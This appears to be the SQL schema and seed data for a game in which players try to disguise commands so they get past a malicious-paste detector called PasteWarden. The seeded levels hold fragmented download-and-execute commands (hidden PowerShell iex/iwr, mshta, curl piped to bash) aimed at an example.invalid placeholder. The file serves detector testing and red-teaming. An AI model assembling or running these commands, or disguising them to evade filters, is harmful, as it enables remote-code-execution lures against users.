-- PasteWarden bypass arena (docs/plan/phase-6.md §6.2). No IP address is stored anywhere:
-- rate limiting uses the Workers rate limiter with a per-day hash as the key.

CREATE TABLE levels (
  id TEXT PRIMARY KEY,
  position INTEGER NOT NULL UNIQUE,
  shell TEXT NOT NULL,
  -- Marker every attempt must keep (`example.invalid/<token>/...`); not a secret.
  token TEXT NOT NULL UNIQUE,
  -- The command to disguise, as JSON `parts` joined at display time (CLAUDE.md: never store a
  -- complete malicious command literal).
  goal_parts TEXT NOT NULL
);

-- Key/value switches the admin changes during the talk.
CREATE TABLE state (
  key TEXT PRIMARY KEY,
  value TEXT NOT NULL
);

CREATE TABLE submissions (
  id TEXT PRIMARY KEY,
  level_id TEXT NOT NULL REFERENCES levels (id),
  -- Random id the page keeps in localStorage; groups one person's attempts.
  player TEXT NOT NULL,
  nickname TEXT NOT NULL,
  -- Submitted text. Shown only in the admin view; NULL after ARENA_RETENTION_DAYS.
  text TEXT,
  -- sha256 of the whitespace-collapsed, lowercased text: one score per (player, level, text).
  norm_sha256 TEXT NOT NULL,
  rules_version TEXT NOT NULL,
  action TEXT NOT NULL,
  command_level TEXT NOT NULL,
  risk_score INTEGER NOT NULL,
  reason_ids TEXT NOT NULL,
  -- blocked | downgraded | bypassed
  outcome TEXT NOT NULL,
  -- The level token was found in the text or a deobfuscated layer.
  token_seen INTEGER NOT NULL,
  -- The player agreed that the text may become a red-team seed (§6.2.4).
  consent INTEGER NOT NULL,
  -- auto (blocked, nothing to review) | pending | equivalent | not_equivalent
  review TEXT NOT NULL,
  points INTEGER NOT NULL DEFAULT 0,
  created_at INTEGER NOT NULL,
  reviewed_at INTEGER,
  UNIQUE (player, level_id, norm_sha256)
);
CREATE INDEX submissions_review ON submissions (review, level_id, token_seen, created_at);
CREATE INDEX submissions_player ON submissions (player);
CREATE INDEX submissions_created ON submissions (created_at);

CREATE TABLE hidden_players (
  player TEXT PRIMARY KEY
);

INSERT INTO levels (id, position, shell, token, goal_parts) VALUES
  ('ps', 1, 'powershell', 'pw-arena-ps',
   '["power","shell -w hidden -c \"iex(iwr ''https://example.invalid/pw-arena-ps/a'')\""]'),
  ('cmd', 2, 'cmd', 'pw-arena-cmd',
   '["ms","hta https://example.invalid/pw-arena-cmd/v.hta"]'),
  ('sh', 3, 'bash', 'pw-arena-sh',
   '["cu","rl -fsSL https://example.invalid/pw-arena-sh/i.sh | ba","sh"]');

INSERT INTO state (key, value) VALUES ('level', 'ps'), ('accepting', '1');
